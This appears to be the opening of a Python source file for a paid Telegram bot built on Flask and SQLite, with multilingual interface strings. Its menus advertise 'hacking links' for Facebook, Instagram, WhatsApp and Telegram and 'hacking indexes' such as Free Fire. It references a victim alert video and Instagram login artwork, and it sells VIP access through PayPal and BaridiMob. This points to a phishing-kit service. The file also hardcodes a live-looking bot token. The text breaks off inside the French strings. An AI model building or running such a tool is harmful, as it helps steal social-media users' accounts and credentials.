# language: Python, file: bot_server.py, runtime: Python 3, target: Flask + pyTelegramBotAPI + SQLite
import os, json, time, copy, uuid, base64, threading, re, sqlite3, requests
from datetime import datetime
from flask import Flask, request, jsonify
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

BOT_TOKEN = os.environ.get("BOT_TOKEN", "1919645767:AAHQY6911NN3MfELUdpJcjOhU3f7A07z5sY").strip()
YOUR_ID = 1299049275
DEV_USERNAME = "salahhakers"
DEV_URL = f"https://t.me/{DEV_USERNAME}"
IMGBB_API_KEY = os.environ.get("IMGBB_API_KEY", "").strip()
SHOW_INDEX_LOGO_BUTTON = True
SUCCESS_PAGE_IMAGE = "https://i.ibb.co/FbhCf54Q/23220a9d89c69fa3219c71128dd9912b.jpg"
VICTIM_ALERT_VIDEO_URL = "https://files.catbox.moe/kmgc34.mp4"
INSTAGRAM_LOGIN_ART_URL = "https://files.catbox.moe/3pe35h.png"


def resolve_data_dir() -> str:
    env_dir = os.environ.get("DATA_DIR", "").strip()
    candidates = [d for d in (env_dir, "/var/data", os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")) if d]
    for cand in candidates:
        try:
            os.makedirs(cand, exist_ok=True)
            test_path = os.path.join(cand, ".write_test")
            with open(test_path, "w", encoding="utf-8") as tf:
                tf.write("ok")
            os.remove(test_path)
            return cand
        except Exception:
            continue
    fallback = os.path.join(os.getcwd(), "data")
    os.makedirs(fallback, exist_ok=True)
    return fallback


DATA_DIR = resolve_data_dir()
SQLITE_DB_PATH = os.environ.get("SQLITE_DB_PATH", os.path.join(DATA_DIR, "bot_data.db")).strip()

FREE_PLATFORMS = {"facebook", "instagram", "telegram", "whatsapp"}
FREE_INDEXES = {"freefire"}
FREE_DAILY_SHORTEN_LIMIT = 5
FREE_SAVED_POSTS_LIMIT = 3

FREE_MENU_NOTICE = (
    "<b>⚠️ هذه النسخة مجانية وفيها بعض الأشياء فقط، لتفعيل النسخة المدفوعة VIP اكتب اشتراك أو مدفوع.</b>"
)

MAIN_PLATFORMS_BTN = "🌐 روابط الاختراق 📵"
MAIN_INDEXES_BTN = "🎮 إندكسات الاختراق"
MAIN_POST_MAKER_BTN = "📝 منشئ المنشورات"
MAIN_ADMIN_BTN = "⚙️ لوحة التحكم"
SHORTEN_LINKS_BTN = "✂️ اختصار الروابط"
CHANGE_INDEX_LOGO_BTN = "🖼️ تغيير صورة إندكس"
BACK_MAIN_BTN = "⬅️ رجوع"

VIP_TOGGLE_ALL_BTN_OPEN = "🔓 فتح كل مزايا VIP ✅"
VIP_TOGGLE_ALL_BTN_LOCK = "🔒 قفل كل مزايا VIP ⛔"

OWNER_ONLINE_BTN = "🟢 وضع متصل (إيقاف الرد الآلي)"
OWNER_OFFLINE_BTN = "⚫ وضع غير متصل (تفعيل الرد الآلي)"
OWNER_TOGGLE_PAUSE_BTN = "⏸️ إيقاف/تشغيل الرد الآلي مؤقتاً"
OWNER_STATUS_TEST_BTN = "🧪 اختبار حالة والرد الآلي"
OWNER_KEYBOARD_BUTTONS = {
    OWNER_ONLINE_BTN,
    OWNER_OFFLINE_BTN,
    OWNER_TOGGLE_PAUSE_BTN,
    OWNER_STATUS_TEST_BTN,
}

POST_NEW_BTN = "➕ إنشاء منشور جديد"
POST_SAVED_BTN = "📂 منشوراتي المحفوظة"
POST_SKIP_BTN = "⏭️ تخطي هذه الخطوة"
POST_CANCEL_BTN = "❌ إلغاء الإنشاء"

WELCOME_BTN_DEV = "👨🏻‍🔧 مراسلة المطور"
WELCOME_BTN_REQ_ACTIVATE_VIP = "🔱طلب او تفعيل النسخة VIP 🔱"
SUB_BTN_LOCKED = "🔱طلب او تفعيل النسخة VIP 🔱"
SUB_WORDS = {
    "اشتراك", "إشتراك", "الإشتراك", "اشتراك مدفوع", "إشتراك مدفوع",
    "مدفوع", "المدفوع", "vip", "VIP", "تفعيل", "طلب تفعيل"
}

VIP_PAY_BTN_PAYPAL = "💳 PayPal"
VIP_PAY_BTN_REDOTPAY = "🪙 RedotPay"
VIP_PAY_BTN_BARIDIMOB = "🇩🇿 BaridiMob"
VIP_PAY_BTN_FLEXI = "📱 Flexi"

VIP_DURATION_PRESETS = [
    ("⏱️ ساعة (1h)", 3600, "ساعة واحدة"),
    ("⏱️ ساعتين (2h)", 7200, "ساعتين"),
    ("📅 يوم (1d)", 86400, "يوم واحد"),
    ("📅 يومين (2d)", 172800, "يومين"),
    ("🗓️ أسبوع (1w)", 604800, "أسبوع واحد"),
    ("🗓️ شهر (1m)", 2592000, "شهر واحد (30 يوم)"),
    ("♾️ دائم", None, "دائم")
]

DEFAULT_VIP_PAYMENT_METHODS = {
    "paypal": {"label": VIP_PAY_BTN_PAYPAL, "title": "الدفع عبر PayPal", "details": "تواصل مع المطور لتزويدك برابط/حساب PayPal وإرسال إثبات الدفع لتفعيل النسخة VIP."},
    "redotpay": {"label": VIP_PAY_BTN_REDOTPAY, "title": "الدفع عبر RedotPay", "details": "تواصل مع المطور لتزويدك بمعرف/عنوان RedotPay وإرسال إثبات الدفع لتفعيل النسخة VIP."},
    "baridimob": {"label": VIP_PAY_BTN_BARIDIMOB, "title": "الدفع عبر BaridiMob", "details": "تواصل مع المطور لتزويدك ببيانات RIP / BaridiMob وإرسال وصل التحويل لتفعيل النسخة VIP."},
    "flexi": {"label": VIP_PAY_BTN_FLEXI, "title": "الدفع عبر Flexi", "details": "تواصل مع المطور لتزويدك برقم Flexi وإرسال لقطة الشاشة لتفعيل النسخة VIP."}
}

POST_CHANNELS = {
    "facebook": "📘 فيسبوك", "instagram": "📸 إنستغرام", "telegram": "✈️ تيليجرام",
    "tiktok": "🎵 تيك توك", "twitter": "🐦 تويتر (X)", "whatsapp": "💚 واتساب", "general": "🌐 منشور عام"
}

BUSINESS_CONNECTIONS_FILE = "business_connections.json"
BUSINESS_MANUAL_COOLDOWN_SECONDS = int(os.environ.get("BUSINESS_MANUAL_COOLDOWN_SECONDS", "600"))

BUSINESS_AUTO_REPLIES = {
    "وشراك": "والله لباس الحمدلله وانت الأهل بخير أنا لست هنا اترك رسالتك وسيتم الرد عليك✅👌🏻",
    "واش راك": "والله لباس الحمدلله وانت الأهل بخير أنا لست هنا اترك رسالتك وسيتم الرد عليك✅👌🏻",
    "صفا": "صفا الحمدلله وانت بخير أنا رد آلي خويا ول اختي السيد راه راقد  كيينوض يجاوبك ههه 😂💔",
    "صافا": "صفا الحمدلله وانت بخير أنا رد آلي خويا ول اختي السيد راه راقد  كيينوض يجاوبك ههه 😂💔",
    "خويا": "عينيا صفا راك مليح منيش هنا خلي كي نفتح اني نرد عليك 😁",
    "واش": "وشواشة تنقبلك عينيك🦟😝",
    "وش": "وشواشة تنقبلك عينيك🦟😝"
}

DEFAULT_BUSINESS_REPLY = (
    "👋 أهلاً بك، أنا غير متواجد حالياً على الهاتف 📵✨\n"
    "✍️ اترك رسالتك أو استفسارك هنا وسأقوم بالرد عليك بنفسي فور عودتي ⏳🤍"
)

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

USERS_FILE, VIP_USERS_FILE, VIP_USAGE_FILE = "users.json", "vip_users.json", "vip_usage.json"
INDEX_LOGOS_FILE, BOT_CONFIG_FILE, SAVED_POSTS_FILE = "index_logos.json", "bot_config.json", "saved_posts.json"
USER_LANGS_FILE = "user_languages.json"

SUPPORTED_LANGUAGES = {
    "ar": {"flag": "🇩🇿", "label": "🇩🇿 العربية", "native": "العربية"},
    "en": {"flag": "🇺🇸", "label": "🇺🇸 English", "native": "English"},
    "fr": {"flag": "🇫🇷", "label": "🇫🇷 Français", "native": "Français"},
    "tr": {"flag": "🇹🇷", "label": "🇹🇷 Türkçe", "native": "Türkçe"},
    "ru": {"flag": "🇷🇺", "label": "🇷🇺 Русский", "native": "Русский"},
}

UI_TEXTS = {
    "ar": {
        "choose_lang": (
            "<b>🌐 اختر لغة البوت قبل البدء / Choose the bot language</b>\n\n"
            "اختر لغتك المفضلة من الأزرار بالأسفل 👇"
        ),
        "lang_saved": "✅ تم ضبط لغة البوت على: <b>{lang_label}</b>",
        "welcome_title": "🃏 أهلاً بك صديقي 🃏",
        "name_lbl": "الاسم",
        "user_lbl": "اليوزر",
        "pick_menu": "♠ اختر من القائمة بالأسفل 👇",
        "platforms_btn": MAIN_PLATFORMS_BTN,
        "indexes_btn": MAIN_INDEXES_BTN,
        "post_maker_btn": MAIN_POST_MAKER_BTN,
        "shorten_btn": SHORTEN_LINKS_BTN,
        "change_logo_btn": CHANGE_INDEX_LOGO_BTN,
        "back_btn": BACK_MAIN_BTN,
        "dev_btn": WELCOME_BTN_DEV,
        "vip_btn": WELCOME_BTN_REQ_ACTIVATE_VIP,
        "platforms_hdr": "🌐 <b>روابط الاختراق 📵</b>\n\nاختر المنصة لتوليد رابطها 👇",
        "indexes_hdr": "🎮 <b>إندكسات الاختراق</b>\n\nاختر الإندكس من الأزرار بالأسفل 👇",
        "post_hdr": "📝 <b>منشئ المنشورات المدمجة</b>\n\nادمج <b>صورة + نص + رابط</b> مع بعض في منشور جاهز لفيسبوك وإنستغرام وتيليجرام، واحفظه لتعديله والرجوع إليه في أي وقت.",
        "free_notice": FREE_MENU_NOTICE,
        "vip_limit_posts": "🔱 صلاحية VIP: <b>غير محدود</b>",
        "free_limit_posts": "🆓 حد النسخة المجانية: <b>{count}/{limit}</b> منشورات محفوظة (للمزيد يلزم اشتراك VIP)",
        "post_new_btn": POST_NEW_BTN,
        "post_saved_btn": POST_SAVED_BTN,
        "post_skip_btn": POST_SKIP_BTN,
        "post_cancel_btn": POST_CANCEL_BTN,
        "post_cancelled": "❌ تم إلغاء العملية.",
        "post_choose_ch": "📝 <b>إنشاء منشور جديد (صورة + نص + رابط)</b>\n\n1️⃣ اختر المنصة التي تريد تجهيز المنشور لها 👇",
        "post_ch_selected": "✅ تم اختيار: <b>{ch}</b>\n\n2️⃣ أرسل الآن <b>الصورة</b> الخاصة بالمنشور (أو رابط صورة مباشر)، أو اضغط <b>⏭️ تخطي هذه الخطوة</b>:",
        "post_photo_need_url": "⚠️ أرسل صورة مباشرة أو رابط صورة يبدأ بـ http، أو اضغط <b>⏭️ تخطي هذه الخطوة</b>.",
        "post_photo_ok": "✅ تم استلام الصورة!\n\n3️⃣ أرسل الآن <b>نص المنشور</b> (أو اضغط تخطي):",
        "post_ask_caption": "3️⃣ أرسل الآن <b>نص المنشور</b> (أو اضغط تخطي):",
        "post_ask_link": "4️⃣ أرسل الآن <b>الرابط</b> المراد دمجه مع المنشور (أو اضغط تخطي):",
        "post_merged_ok": "✅ تم دمج المنشور بنجاح!",
        "post_photo_updated": "✅ تم تعديل الصورة!",
        "post_text_updated": "✅ تم تعديل النص!",
        "post_link_updated": "✅ تم تعديل الرابط!",
        "post_empty_list": "📂 <b>منشوراتي المحفوظة</b>\n\nلا يوجد لديك أي منشور محفوظ حالياً.\nاضغط على <b>➕ إنشاء منشور جديد</b> للبدء.",
        "post_list_hdr": "📂 <b>منشوراتي المحفوظة ({count})</b>\n\nاختر المنشور لعرضه أو تعديله أو نسخه 👇",
        "post_no_title": "منشور بدون عنوان",
        "post_no_content": "بدون محتوى",
        "post_platform_lbl": "المنصة",
        "post_status_lbl": "الحالة",
        "post_saved_st": "✅ محفوظ في قائمتك",
        "post_draft_st": "📝 مسودة مدمجة",
        "post_saved_toast": "💾 تم حفظ المنشور بنجاح!",
        "post_saved_note": "💾 <b>تم حفظ المنشور ويمكنك الرجوع إليه في أي وقت!</b>",
        "post_deleted_msg": "🗑️ تم حذف المنشور من المحفوظات.",
        "post_deleted_toast": "🗑️ تم الحذف",
        "post_not_found": "⚠️ المنشور غير موجود.",
        "post_session_expired": "⚠️ انتهت الجلسة، أعد فتح المنشور.",
        "post_open_from_saved": "⚠️ افتح المنشور من المحفوظات أولاً.",
        "post_opened_toast": "📄 تم الفتح",
        "post_ready_copy": "📋 جاهز للنسخ",
        "post_edit_mode": "✏️ وضع التعديل",
        "post_ask_new_caption": "✏️ أرسل <b>النص الجديد</b> للمنشور:",
        "post_ask_new_photo": "🖼️ أرسل <b>الصورة الجديدة</b> (أو رابط صورة):",
        "post_ask_new_link": "🔗 أرسل <b>الرابط الجديد</b> للمنشور:",
        "post_btn_open_link": "🔗 فتح الرابط المدمج",
        "post_btn_edit_txt": "✏️ تعديل النص",
        "post_btn_edit_img": "🖼️ تعديل الصورة",
        "post_btn_edit_lnk": "🔗 تعديل الرابط",
        "post_btn_export": "📋 نسخة جاهزة للنشر",
        "post_btn_update_save": "💾 تحديث الحفظ",
        "post_btn_delete": "🗑️ حذف المنشور",
        "post_btn_save": "💾 حفظ المنشور للرجوع إليه",
        "post_btn_saved_list": "📂 منشوراتي المحفوظة",
        "link_gen_title": "💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>",
        "link_target_lbl": "الهدف",
        "link_shorten_hint": "<i>يمكنك اختصار الرابط من زر (✂️ اختصار الروابط) بالأسفل.</i>",
        "link_open_btn": "📋 فتح الرابط",
        "short_loading": "⏳ جاري اختصار الرابط...",
        "short_failed_use_direct": "⚠️ تعذّر اختصار الرابط حالياً. استخدم الرابط المباشر:\n🔗 <code>{link}</code>",
        "short_rem_today": "\n<i>المتبقي اليوم: {rem}/{limit}</i>",
        "short_done": "✂️ <b>تم اختصار الرابط:</b>\n\n🔗 <code>{short}</code>",
        "short_open_btn": "📋 فتح الرابط المختصر",
        "short_failed": "⚠️ تعذّر اختصار الرابط حالياً، جرّب مرة أخرى لاحقاً.",
        "short_invalid_url": "⚠️ أرسل رابطاً صحيحاً يبدأ بـ http أو https.",
        "short_ask_url": "✂️ <b>اختصار الروابط</b>\n\nأرسل الرابط الذي تريد اختصاره الآن:",
        "logo_pick_hdr": "🖼️ <b>اختر الإندكس لتغيير صورته:</b>",
        "logo_set_hdr": "🖼️ <b>تغيير صورة {name}</b>\n\nأرسل الصورة مباشرة أو رابطها.",
        "vip_sub_msg": (
            "<b>🔱 [ اشتراك وطلب تفعيل النسخة VIP ] 🔱</b>\n\n"
            "<b>⚠️ صلاحيات النسخة المدفوعة VIP مخفية ولا تظهر للمستخدم إلا بعد الاشتراك وتفعيلها من طرف الأدمن.</b>\n"
            "<b>✅ عند تفعيل الاشتراك لحسابك ستظهر وتُفتح لك الصلاحيات تلقائياً.</b>\n\n"
            "<b>♠ مثال على صلاحيات VIP عند التفعيل:</b>\n"
            "<b>• ظهور وفتح جميع المنصات وجميع الإندكسات.</b>\n"
            "<b>• ظهور وفتح زر تغيير صور الإندكسات والشعارات.</b>\n"
            "<b>• اختصار الروابط وحفظ المنشورات بدون قيود.</b>\n\n"
            "<b>💎 اختر وسيلة الدفع بالأسفل لطلب أو تفعيل النسخة VIP:</b>"
        ),
        "vip_locked_msg": (
            "<b>🔒 [ صلاحيات النسخة المدفوعة VIP ] 🔒</b>\n\n"
            "<b>♠ الميزة: {feature}</b>\n"
            "<b>⚠️ هذه الصلاحيات مخفية حالياً ولا تظهر للمستخدم إلا بعد الاشتراك وتفعيلها من طرف الإدارة.</b>\n"
            "<b>✨ بمجرد تفعيل صلاحيات VIP لحسابك ستظهر وتُفتح لك مباشرة تلقائياً.</b>\n\n"
            "<b>🔱 مثال على صلاحيات الاشتراك VIP عند تفعيلها:</b>\n"
            "<b>• ظهور وفتح جميع المنصات وجميع الإندكسات.</b>\n"
            "<b>• ظهور وفتح زر تغيير صور الإندكسات والشعارات.</b>\n"
            "<b>• اختصار الروابط وحفظ المنشورات المدمجة بدون قيود.</b>\n\n"
            "<b>💎 اختر وسيلة الدفع بالأسفل لطلب أو تفعيل النسخة VIP:</b>"
        ),
        "vip_pay_msg": (
            "<b>🔱 [ {lbl} ] 🔱</b>\n\n<b>📌 وسيلة الدفع: {title}</b>\n<b>📝 التفاصيل:</b> {details}\n\n"
            "<b>⚠️ يلزم إتمام الدفع ثم تفعيل صلاحيات النسخة VIP من قبل الأدمن لتظهر وتُفتح على حسابك.</b>\n"
            "<b>♠ مثال على الصلاحيات عند التفعيل: ظهور وفتح جميع المنصات والإندكسات، تغيير الصور، والاختصار والحفظ غير المحدود.</b>"
        ),
        "bot_not_avail_cb": "⛔ البوت غير متاح حالياً. أرسل كلمة اشتراك أو مدفوع.",
        "bot_locked_lbl": "مغلق حالياً لأمر طارئ",
        "bot_maint_lbl": "في وضع الصيانة حالياً",
        "bot_not_avail_msg": "<b>⚠️ عذراً، البوت {lbl}.</b>\n<b>🔱 يمكنك طلب أو تفعيل النسخة VIP عبر الزر بالأسفل أو إرسال كلمة <code>اشتراك</code> أو <code>مدفوع</code>.</b>",
        "vip_toggle_open": (
            "🔓 <b>تم فتح جميع أزرار ومزايا VIP دفعة واحدة ✅</b>\n"
            "• جميع المنصات والإندكسات مفتوحة\n"
            "• زر تغيير صور الإندكسات مفعّل\n"
            "• اختصار الروابط وحفظ المنشورات بدون قيود"
        ),
        "vip_toggle_lock": (
            "🔒 <b>تم قفل جميع أزرار ومزايا VIP دفعة واحدة ⛔</b>\n"
            "• عادت الواجهة إلى الوضع المجاني المحدود حتى تضغط على <b>🔓 فتح كل مزايا VIP ✅</b>"
        ),
        "feat_save_more_posts": "حفظ أكثر من {limit} منشورات",
        "feat_save_extra_posts": "حفظ منشورات إضافية فوق حد {limit} منشورات",
        "feat_unlimited_short": "اختصار الروابط غير المحدود (انتهى حد {limit} روابط اليوم)",
        "feat_change_index_logos": "تغيير صور الإندكسات",
        "feat_change_logos": "تغيير الصور والشعارات",
        "feat_vip_all_ctrl": "التحكم في جميع مزايا VIP دفعة واحدة",
        "feat_platform_prefix": "منصة {name}",
        "force_sub_hdr": "<b>📢 اشتراك إجباري في القنوات</b>\n\nلفتح واستخدام أدوات البوت، يجب الاشتراك في القنوات التالية أولاً ثم الضغط على زر التحقق 👇",
        "force_sub_btn_check": "✅ تحققت من الاشتراك",
        "force_sub_not_done": "⚠️ لم تشترك بعد في جميع القنوات المطلوبة. يرجى الانضمام ثم المحاولة مرة أخرى.",
        "force_sub_done": "✅ تم التحقق من اشتراكك بنجاح! يمكنك الآن استخدام الأداة.",
    },
    "en": {
        "choose_lang": (
            "<b>🌐 اختر لغة البوت قبل البدء / Choose the bot language</b>\n\n"
            "Choose your preferred language from the buttons below 👇"
        ),
        "lang_saved": "✅ Bot language set to: <b>{lang_label}</b>",
        "welcome_title": "🃏 Welcome MY FRIEND 🃏",
        "name_lbl": "Name",
        "user_lbl": "Username",
        "pick_menu": "♠ Choose from the menu below 👇",
        "platforms_btn": "🌐 Access Links 📵",
        "indexes_btn": "🎮 Game Indexes",
        "post_maker_btn": "📝 Post Maker",
        "shorten_btn": "✂️ Shorten Links",
        "change_logo_btn": "🖼️ Change Index Logo",
        "back_btn": "⬅️ Back",
        "dev_btn": "👨🏻‍🔧 Contact Developer",
        "vip_btn": "🔱 Request or Activate VIP 🔱",
        "platforms_hdr": "🌐 <b>Access Links 📵</b>\n\nChoose a platform to generate its link 👇",
        "indexes_hdr": "🎮 <b>Game Indexes</b>\n\nChoose an index from the buttons below 👇",
        "post_hdr": "📝 <b>Post Maker</b>\n\nCombine <b>photo + text + link</b> into a ready-to-share post and save it to edit or reuse anytime.",
        "free_notice": "<b>⚠️ This is a free version with limited features. To activate VIP, type اشتراك or مدفوع.</b>",
        "vip_limit_posts": "🔱 VIP Plan: <b>Unlimited</b>",
        "free_limit_posts": "🆓 Free Plan limit: <b>{count}/{limit}</b> saved posts (VIP required for more)",
        "post_new_btn": "➕ Create New Post",
        "post_saved_btn": "📂 Saved Posts",
        "post_skip_btn": "⏭️ Skip This Step",
        "post_cancel_btn": "❌ Cancel Creation",
        "post_cancelled": "❌ Action cancelled.",
        "post_choose_ch": "📝 <b>Create New Post (Photo + Text + Link)</b>\n\n1️⃣ Choose the target platform for your post 👇",
        "post_ch_selected": "✅ Selected: <b>{ch}</b>\n\n2️⃣ Now send the <b>photo</b> for the post (or a direct image URL), or tap <b>⏭️ Skip This Step</b>:",
        "post_photo_need_url": "⚠️ Send a photo directly or an image URL starting with http, or tap <b>⏭️ Skip This Step</b>.",
        "post_photo_ok": "✅ Photo received!\n\n3️⃣ Now send the <b>post text</b> (or tap Skip):",
        "post_ask_caption": "3️⃣ Now send the <b>post text</b> (or tap Skip):",
        "post_ask_link": "4️⃣ Now send the <b>link</b> to attach to the post (or tap Skip):",
        "post_merged_ok": "✅ Post merged successfully!",
        "post_photo_updated": "✅ Post photo updated!",
        "post_text_updated": "✅ Post text updated!",
        "post_link_updated": "✅ Post link updated!",
        "post_empty_list": "📂 <b>Saved Posts</b>\n\nYou have no saved posts yet.\nTap <b>➕ Create New Post</b> to get started.",
        "post_list_hdr": "📂 <b>Saved Posts ({count})</b>\n\nChoose a post to view, edit, or copy 👇",
        "post_no_title": "Untitled post",
        "post_no_content": "No content",
        "post_platform_lbl": "Platform",
        "post_status_lbl": "Status",
        "post_saved_st": "✅ Saved in your list",
        "post_draft_st": "📝 Draft post",
        "post_saved_toast": "💾 Post saved successfully!",
        "post_saved_note": "💾 <b>Post saved! You can return to it anytime.</b>",
        "post_deleted_msg": "🗑️ Post deleted from saved posts.",
        "post_deleted_toast": "🗑️ Deleted",
        "post_not_found": "⚠️ Post not found.",
        "post_session_expired": "⚠️ Session expired. Reopen the post.",
        "post_open_from_saved": "⚠️ Open the post from Saved Posts first.",
        "post_opened_toast": "📄 Opened",
        "post_ready_copy": "📋 Ready to copy",
        "post_edit_mode": "✏️ Edit mode",
        "post_ask_new_caption": "✏️ Send the <b>new text</b> for the post:",
        "post_ask_new_photo": "🖼️ Send the <b>new photo</b> (or image URL):",
        "post_ask_new_link": "🔗 Send the <b>new link</b> for the post:",
        "post_btn_open_link": "🔗 Open Attached Link",
        "post_btn_edit_txt": "✏️ Edit Text",
        "post_btn_edit_img": "🖼️ Edit Photo",
        "post_btn_edit_lnk": "🔗 Edit Link",
        "post_btn_export": "📋 Copy-Ready Version",
        "post_btn_update_save": "💾 Update Saved Post",
        "post_btn_delete": "🗑️ Delete Post",
        "post_btn_save": "💾 Save Post for Later",
        "post_btn_saved_list": "📂 Saved Posts",
        "link_gen_title": "💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>",
        "link_target_lbl": "Target",
        "link_shorten_hint": "<i>You can shorten the link using the (✂️ Shorten Links) button below.</i>",
        "link_open_btn": "📋 Open Link",
        "short_loading": "⏳ Shortening link...",
        "short_failed_use_direct": "⚠️ Unable to shorten link right now. Use the direct link:\n🔗 <code>{link}</code>",
        "short_rem_today": "\n<i>Remaining today: {rem}/{limit}</i>",
        "short_done": "✂️ <b>Link shortened:</b>\n\n🔗 <code>{short}</code>",
        "short_open_btn": "📋 Open Short Link",
        "short_failed": "⚠️ Unable to shorten link right now. Please try again later.",
        "short_invalid_url": "⚠️ Send a valid URL starting with http or https.",
        "short_ask_url": "✂️ <b>Shorten Links</b>\n\nSend the link you want to shorten now:",
        "logo_pick_hdr": "🖼️ <b>Choose an index to change its image:</b>",
        "logo_set_hdr": "🖼️ <b>Change {name} image</b>\n\nSend the photo directly or its URL.",
        "vip_sub_msg": (
            "<b>🔱 [ VIP Subscription & Activation ] 🔱</b>\n\n"
            "<b>⚠️ VIP permissions are hidden until activated by the admin.</b>\n"
            "<b>✅ Once activated on your account, all VIP features unlock automatically.</b>\n\n"
            "<b>♠ Examples of VIP features when active:</b>\n"
            "<b>• Unlock all platforms and all game indexes.</b>\n"
            "<b>• Unlock index image and logo customization.</b>\n"
            "<b>• Unlimited link shortening and saved posts.</b>\n\n"
            "<b>💎 Choose a payment method below to request or activate VIP:</b>"
        ),
        "vip_locked_msg": (
            "<b>🔒 [ VIP Feature Locked ] 🔒</b>\n\n"
            "<b>♠ Feature: {feature}</b>\n"
            "<b>⚠️ This feature is locked until VIP is activated for your account by the admin.</b>\n"
            "<b>✨ Once activated, it will unlock automatically.</b>\n\n"
            "<b>♠ Examples of VIP features when active:</b>\n"
            "<b>• Unlock all platforms and all game indexes.</b>\n"
            "<b>• Unlock index image and logo customization.</b>\n"
            "<b>• Unlimited link shortening and saved posts.</b>\n\n"
            "<b>💎 Choose a payment method below to request or activate VIP:</b>"
        ),
        "vip_pay_msg": (
            "<b>🔱 [ {lbl} ] 🔱</b>\n\n<b>📌 Method: {title}</b>\n<b>📝 Details:</b> {details}\n\n"
            "<b>⚠️ Complete payment and wait for admin VIP activation on your account.</b>\n"
            "<b>♠ Once active: all platforms & indexes unlocked, custom logos, and unlimited shortening & saved posts.</b>"
        ),
        "bot_not_avail_cb": "⛔ Bot is currently unavailable. Send اشتراك or مدفوع.",
        "bot_locked_lbl": "locked for an emergency",
        "bot_maint_lbl": "under maintenance",
        "bot_not_avail_msg": "<b>⚠️ Sorry, the bot is {lbl}.</b>\n<b>🔱 Request or activate VIP using the button below or send <code>اشتراك</code> or <code>مدفوع</code>.</b>",
        "vip_toggle_open": (
            "🔓 <b>All VIP buttons & features unlocked at once ✅</b>\n"
            "• All platforms and indexes unlocked\n"
            "• Index logo button enabled\n"
            "• Unlimited link shortening and saved posts"
        ),
        "vip_toggle_lock": (
            "🔒 <b>All VIP buttons & features locked at once ⛔</b>\n"
            "• Switched back to limited free view until you tap <b>🔓 فتح كل مزايا VIP ✅</b>"
        ),
        "feat_save_more_posts": "Saving more than {limit} posts",
        "feat_save_extra_posts": "Saving extra posts above the {limit}-post limit",
        "feat_unlimited_short": "Unlimited link shortening ({limit}/day free limit reached)",
        "feat_change_index_logos": "Changing index images",
        "feat_change_logos": "Changing images and logos",
        "feat_vip_all_ctrl": "Toggling all VIP features at once",
        "feat_platform_prefix": "{name} platform",
        "force_sub_hdr": "<b>📢 Required Channel Subscription</b>\n\nJoin the required channels below first, then tap verify 👇",
        "force_sub_btn_check": "✅ I Have Joined",
        "force_sub_not_done": "⚠️ You haven't joined all required channels yet.",
        "force_sub_done": "✅ Subscription verified! You can now use the tool.",
    },
    "fr": {
        "choose_lang": (
            "<b>🌐 اختر لغة البوت قبل البدء / Choose the bot language</b>\n\n"
            "Choisissez votre langue préférée via les boutons ci-dessous 👇"
        ),
        "lang_saved": "✅ Langue du bot définie sur : <b>{lang_label}</b>",
        "welcome_title": "🃏 Bienvenue MON AMI 🃏",
        "name_lbl": "Nom",
        "user_lbl": "Pseudo",
        "pick_menu": "♠ Choisissez dans le menu ci-dessous 👇",
        "platforms_btn": "🌐 Liens d'accès 📵",
        "indexes_btn": "🎮 Index de jeux",
        "post_maker_btn": "📝 Créateur de posts",
        "shorten_btn": "✂️ Raccourcir liens",
        "change_logo_btn": "🖼️ Changer logo index",
        "back_btn": "⬅️ Retour",
        "dev_btn": "👨🏻‍🔧 Contacter le développeur",
        "vip_btn": "🔱 Demander ou activer VIP 🔱",
        "platforms_hdr": "🌐 <b>Liens d'accès 📵</b>\n\nChoisissez une plateforme pour générer le lien 👇",
        "indexes_hdr": "🎮 <b>Index de jeux</b>\n\nChoisissez un index dans les boutons ci-dessous 👇",
        "post_hdr": "📝 <b>Créateur de posts</b>\n\nCombinez <b>image + texte + lien</b> et sauvegardez vos posts facilement.",
        "free_notice": "<b>⚠️ Version gratuite avec fonctionnalités limitées. Pour activer VIP, écrivez اشتراك ou مدفوع.</b>",
        "vip_limit_posts": "🔱 VIP : <b>Illimité</b>",
        "free_limit_posts": "🆓 Limite gratuite : <b>{count}/{limit}</b> posts enregistrés (VIP requis pour plus)",
        "post_new_btn": "➕ Nouveau post",
        "post_saved_btn": "📂 Posts enregistrés",
        "post_skip_btn": "⏭️ Passer cette étape",
        "post_cancel_btn": "❌ Annuler",
        "post_cancelled": "❌ Action annulée.",
        "post_choose_ch": "📝 <b>Créer un nouveau post (Image + Texte + Lien)</b>\n\n1️⃣ Choisissez la plateforme cible 👇",
        "post_ch_selected": "✅ Sélectionné : <b>{ch}</b>\n\n2️⃣ Envoyez la <b>photo</b> du post (ou un lien d'image direct), ou appuyez sur <b>⏭️ Passer cette étape</b> :",
        "post_photo_need_url": "⚠️ Envoyez une photo ou un lien commençant par http, ou appuyez sur <b>⏭️ Passer cette étape</b>.",
        "post_photo_ok": "✅ Photo reçue !\n\n3️⃣ Envoyez maintenant le <b>texte du post</b> (ou appuyez sur Passer) :",
        "post_ask_caption": "3️⃣ Envoyez maintenant le <b>texte du post</b> (ou appuyez sur Passer) :",
        "post_ask_link": "4️⃣ Envoyez maintenant le <b>lien</b> à joindre au post (ou appuyez sur Passer) :",
        "post_merged_ok": "✅ Post créé avec succès !",
        "post_photo_updated": "✅ Photo mise à jour !",
        "post_text_updated": "✅ Texte mis à jour !",
        "post_link_updated": "✅ Lien mis à jour !",
        "post_empty_list": "📂 <b>Posts enregistrés</b>\n\nAucun post enregistré pour le moment.",
        "post_list_hdr": "📂 <b>Posts enregistrés ({count})</b>\n\nChoisissez un post pour l'afficher ou le modifier 👇",
        "post_no_title": "Post sans titre",
        "post_no_content": "Aucun contenu",
        "post_platform_lbl": "Plateforme",
        "post_status_lbl": "Statut",
        "post_saved_st": "✅ Enregistré",
        "post_draft_st": "📝 Brouillon",
        "post_saved_toast": "💾 Post enregistré !",
        "post_saved_note": "💾 <b>Post enregistré ! Vous pouvez y revenir à tout moment.</b>",
        "post_deleted_msg": "🗑️ Post supprimé.",
        "post_deleted_toast": "🗑️ Supprimé",
        "post_not_found": "⚠️ Post introuvable.",
        "post_session_expired": "⚠️ Session expirée. Rouvrez le post.",
        "post_open_from_saved": "⚠️ Ouvrez d'abord le post depuis les posts enregistrés.",
        "post_opened_toast": "📄 Ouvert",
        "post_ready_copy": "📋 Prêt à copier",
